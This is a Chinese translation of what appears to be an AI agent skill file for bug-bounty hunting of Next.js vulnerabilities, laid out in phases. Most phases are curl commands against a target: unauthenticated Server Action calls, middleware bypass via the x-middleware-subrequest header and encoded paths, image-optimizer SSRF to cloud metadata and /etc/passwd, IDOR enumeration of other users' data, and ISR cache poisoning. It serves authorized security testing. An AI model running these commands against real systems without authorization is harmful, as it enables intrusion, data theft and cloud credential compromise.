---
name: hunt-nextjs
description: Hunt Next.js specific vulnerabilities — Server Actions arbitrary function execution, Middleware auth bypass via static asset paths, ISR cache poisoning, Image Optimization SSRF (/_next/image), RSC payload leakage, getServerSideProps injection, source map exposure, debug endpoint leakage. Use when target runs Next.js 13/14/15 or any React SSR framework.
sources: "cve_database (CVE-2024-34351 / GHSA-fr5h-rqp8-mj6g), Next.js advisories"
report_count: 0
---

> 仅供文档查阅的简体中文译本，不是运行时提示词，请勿复制回 skills/ 或 commands/ 目录。英文原文：[skills/hunt-nextjs/SKILL.md](../../../../skills/hunt-nextjs/SKILL.md)

# HUNT-NEXTJS：Next.js / SSR 框架漏洞

## 高价值目标

绕过认证或能够达成 SSRF 的 Next.js 特有缺陷 = 高危/严重。

**价值最高的利用链：**

- **Server Actions 认证绕过**：Server Actions 只在客户端强制认证 → 直接调用 action ID → 未授权的数据修改或外带
- **通过 `/_next/static/` 绕过中间件**：中间件会跳过静态资源路径 → 可通过 `/_next/data/` IDOR 访问受保护路由
- **`/_next/image` SSRF**：图像优化器抓取攻击者控制的 URL → 内部网络扫描或云元数据
- **ISR 过期缓存投毒**：将恶意内容注入被缓存页面，随后提供给所有用户
- **RSC payload 泄露**：React Server Component flight 数据包含本不应给客户端的服务端 props

---

## 攻击面信号

```
/_next/image?url=&w=&q=          Image optimizer — SSRF candidate
/_next/data/BUILD_ID/*.json      Prerendered page data — IDOR candidate
/__nextjs_original-stack-frame   Debug stack frame endpoint
/_next/static/chunks/            JS bundles — source map candidate
/api/                            API routes — standard hunt surface
__NEXT_DATA__ in HTML            SSR props leaked to client
x-nextjs-* response headers      Confirms Next.js
```

---

## Phase 1：指纹识别与版本检测

```bash
# Confirm Next.js and get build ID
curl -s https://$TARGET/ | grep -oP '"buildId":"[^"]+"'
curl -sI https://$TARGET/ | grep -i "x-powered-by\|x-nextjs"

# Extract build ID for /_next/data/ paths
BUILD_ID=$(curl -s https://$TARGET/ | grep -oP '"buildId":"\K[^"]+')
echo "Build ID: $BUILD_ID"

# Check Next.js version via package disclosure
curl -s https://$TARGET/_next/static/chunks/framework*.js | grep -oP '"next":"[^"]+"'

# Source map exposure
curl -s "https://$TARGET/_next/static/chunks/pages/index.js.map" | head -5
curl -s "https://$TARGET/_next/static/chunks/main.js.map" | head -5
```

---

## Phase 2：滥用 Server Actions

```bash
# Server Actions in Next.js 14+ use x-action-id or Next-Action header
# Find action IDs in HTML source or JS bundles
curl -s https://$TARGET/ | grep -oP '"action":"[a-f0-9]+"'
grep -r "createActionURL\|$$ACTION_" recon/$TARGET/ --include="*.js" 2>/dev/null

# Call Server Action directly without auth
curl -s -X POST https://$TARGET/target-page \
  -H "Next-Action: ACTION_ID_HERE" \
  -H "Content-Type: multipart/form-data; boundary=----" \
  -H "Cookie: " \
  --data-raw $'------\r\nContent-Disposition: form-data; name="1"\r\n\r\n[]\r\n------\r\n'

# Test: does the action execute without a valid session?
# If it returns data or mutates state → auth enforcement is client-side only
```

---

## Phase 3：中间件认证绕过

```bash
# Next.js middleware runs on edge runtime and may skip certain paths
# Test protected route directly
curl -s -o /dev/null -w "%{http_code}" https://$TARGET/admin/dashboard
# → 200 means accessible

# Test via /_next/data/ (SSG/ISR JSON) — middleware may not apply
curl -s "https://$TARGET/_next/data/$BUILD_ID/admin/dashboard.json"

# Test via static asset path prefix (middleware matcher may exclude /_next/static)
curl -s "https://$TARGET/_next/static/../admin/dashboard"

# Encoded path bypass
curl -s "https://$TARGET/%5Fnext/data/$BUILD_ID/admin/users.json"
curl -s "https://$TARGET/_next/data/$BUILD_ID/..%2Fadmin%2Fusers.json"
```

---

### 通过 `x-middleware-subrequest` 绕过中间件（CVE-2025-29927）

当该请求头声称这是一次内部子请求时，Next 会完全跳过中间件执行，从而绕过受控路由上的认证/重定向中间件。

```bash
curl -s -o /dev/null -w "%{http_code}" https://$TARGET/admin/dashboard \
  -H "x-middleware-subrequest: middleware:middleware:middleware:middleware:middleware"
# also: -H "x-middleware-subrequest: src/middleware"  and  "pages/_middleware"
# 200 on a middleware-gated route = bypassed. Fixed 12.3.5 / 13.5.9 / 14.2.25 / 15.2.3.
```

## Phase 4：图像优化 SSRF（`/_next/image`）

```bash
# Basic SSRF test — internal metadata
curl -s "https://$TARGET/_next/image?url=http://169.254.169.254/latest/meta-data/&w=64&q=75"

# Protocol bypass attempts
curl -s "https://$TARGET/_next/image?url=file:///etc/passwd&w=64&q=75"
curl -s "https://$TARGET/_next/image?url=http://127.0.0.1:6379/&w=64&q=75"

# OOB detection — use a UNIQUE per-test subdomain so callbacks can't be confused
COLLAB="http://UNIQUE.COLLAB_HOST"
curl -s "https://$TARGET/_next/image?url=$COLLAB/nextjs-ssrf&w=64&q=75"
# Check Interactsh/Burp Collaborator for DNS/HTTP callback on that exact subdomain
```

**误报防护（在声称 SSRF 之前阅读）：** `/_next/image` 只会抓取
`next.config.js` 中 `images.remotePatterns` / `images.domains` 允许的 URL。
不在白名单内的 `url` 默认返回 **400**，那是优化器正常的白名单拒绝，而不是被你
绕过的“拦截”。**200** 返回的是*优化后的图片*，而不是上游响应体，所以仅凭状态码
永远不能确认 SSRF。只能通过**向唯一 Collaborator 子域发起的带外回调**（见上），
或通过对比已知内部与已知外部目标的响应体来确认。不要仅凭状态码报告。

> 注意：CVE-2024-34351（Next.js SSRF，GHSA-fr5h-rqp8-mj6g，影响 13.4.0
> 至 < 14.1.1，已在 14.1.1 修复）是一个 **Server Actions** SSRF：一个信任
> `Host` 头的相对重定向，而不是 `/_next/image` 缺陷，并且它
> 不影响像 Vercel 这样按 Host 路由的提供商。Server
> Actions 攻击面见 Phase 2。

---

## Phase 5：`/_next/data/` IDOR 与数据泄露

```bash
# Enumerate prerendered JSON for user-specific data
# Pattern: /_next/data/BUILD_ID/[page].json or /_next/data/BUILD_ID/[dynamic]/[id].json
curl -s "https://$TARGET/_next/data/$BUILD_ID/profile.json" \
  -H "Cookie: session=VICTIM_SESSION"

# Try other users' data
for ID in 1 2 3 100 1000; do
  curl -s "https://$TARGET/_next/data/$BUILD_ID/users/$ID.json" | head -3
done

# Check __NEXT_DATA__ in HTML for sensitive server-side props
curl -s "https://$TARGET/dashboard" | \
  python3 -c "import sys,re,json; m=re.search(r'<script id=\"__NEXT_DATA__\"[^>]*>(.*?)</script>',sys.stdin.read(),re.S); print(json.dumps(json.loads(m.group(1)),indent=2) if m else 'not found')"
```

---

## Phase 6：ISR 缓存投毒

```bash
# ISR pages regenerate on request after revalidation period
# If user input influences the static page content without sanitization:
# 1. Trigger revalidation with malicious input in URL/query
# 2. Injected content cached and served to all users

# Test: does query param affect cached page content?
# Use a UNIQUE marker (not a generic <script>) so a match proves YOUR input landed,
# and confirm the response was actually CACHED + served to a DIFFERENT client.
MARK="zqx$(date +%s)"
# 1) Poison with the marker
curl -s "https://$TARGET/blog/test-post?preview=<b>$MARK</b>" -o /dev/null
# 2) Re-fetch the CLEAN url (no query) from a fresh client and grep the marker.
#    Body-diff clean-vs-poisoned and check x-nextjs-cache / age headers — a reflected
#    marker WITHOUT proof it persists in the cache key is just reflection, not poisoning.
curl -si "https://$TARGET/blog/test-post" | grep -iE "$MARK|x-nextjs-cache|age:"

# On-demand revalidation endpoint (if exposed)
curl -s "https://$TARGET/api/revalidate?secret=GUESS&path=/blog/test"
curl -s "https://$TARGET/api/revalidate?token=GUESS&path=/admin"
```

---

## Phase 7：调试与栈帧端点

**前提：** `__nextjs_launch-editor` 和 `__nextjs_original-stack-frame` 是
react-dev-overlay 中间件，只在 `next dev` 下挂载。生产构建
（`next build && next start`）不会注册这些路由：这里的 404
是正常且预期的结果，而不是需要绕过的“过滤器”。只有在极少见的错误配置
（真的在生产环境运行 `next dev`）下才可达。
将任何非 404 视为真实发现项；**不要**报告 404/被过滤的响应作为确认。

```bash
# First confirm dev mode is actually exposed (anything but 404 = dev server in prod)
curl -s -o /dev/null -w "%{http_code}" \
  "https://$TARGET/__nextjs_original-stack-frame?isServer=true&errorMessage=test"

# Only if the above is NOT 404: the launch-editor / stack-frame endpoints can
# reference local files (file-read surface of a dev server wrongly exposed)
curl -s "https://$TARGET/__nextjs_launch-editor?file=../../etc/passwd&line=1"
curl -s "https://$TARGET/__nextjs_original-stack-frame" \
  --data '{"file":"/etc/passwd","line":1,"column":1}'
```

---

## Phase 8：环境变量泄露

```bash
# NEXT_PUBLIC_* vars are baked into JS bundles — grep for secrets
curl -s "https://$TARGET/_next/static/chunks/pages/_app.js" | \
  grep -oE "NEXT_PUBLIC_[A-Z_]+['\"]?\s*[:=]\s*['\"]?[^'\"&\s]+"

# Check for non-public vars accidentally exposed
curl -s https://$TARGET/ | python3 -c "
import sys, re, json
m = re.search(r'__NEXT_DATA__.*?({.*?})</script>', sys.stdin.read(), re.S)
if m:
    d = json.loads(m.group(1))
    print(json.dumps(d.get('props', {}), indent=2))
"
```

---

## 利用链表

| Next.js 发现项       | 链接到                        | 影响                  |
| -------------------- | ----------------------------- | --------------------- |
| Server Action 无认证 | 直接调用特权变更操作          | 数据篡改 / 管理员访问 |
| `/_next/image` SSRF  | 云元数据 → IAM 凭据           | 云环境失陷            |
| `/_next/data/` IDOR  | 其他用户的服务端 props        | PII / token 外带      |
| 中间件绕过           | 受保护的管理路由              | 认证绕过              |
| 源码映射暴露         | 重建 TS 源码 → 寻找硬编码密钥 | 发现更多漏洞          |
| `__NEXT_DATA__` 泄露 | HTML 中的服务端密钥           | API 密钥 / token      |

---

## 验证

✅ Server Action：action 在没有有效会话的情况下执行，返回数据或修改状态
✅ SSRF：从 `/_next/image` SSRF 收到 DNS/HTTP 回调
✅ 中间件绕过：无认证 cookie 时受保护路由返回 200
✅ 数据泄露：`__NEXT_DATA__` 包含非公开密钥或其他用户的 PII

**严重性：**

- Server Action 认证绕过 → 数据修改：高危/严重
- 图像 SSRF → 云元数据：严重
- 中间件绕过 → 管理面板：高危
- 仅源码映射暴露：低危至中危
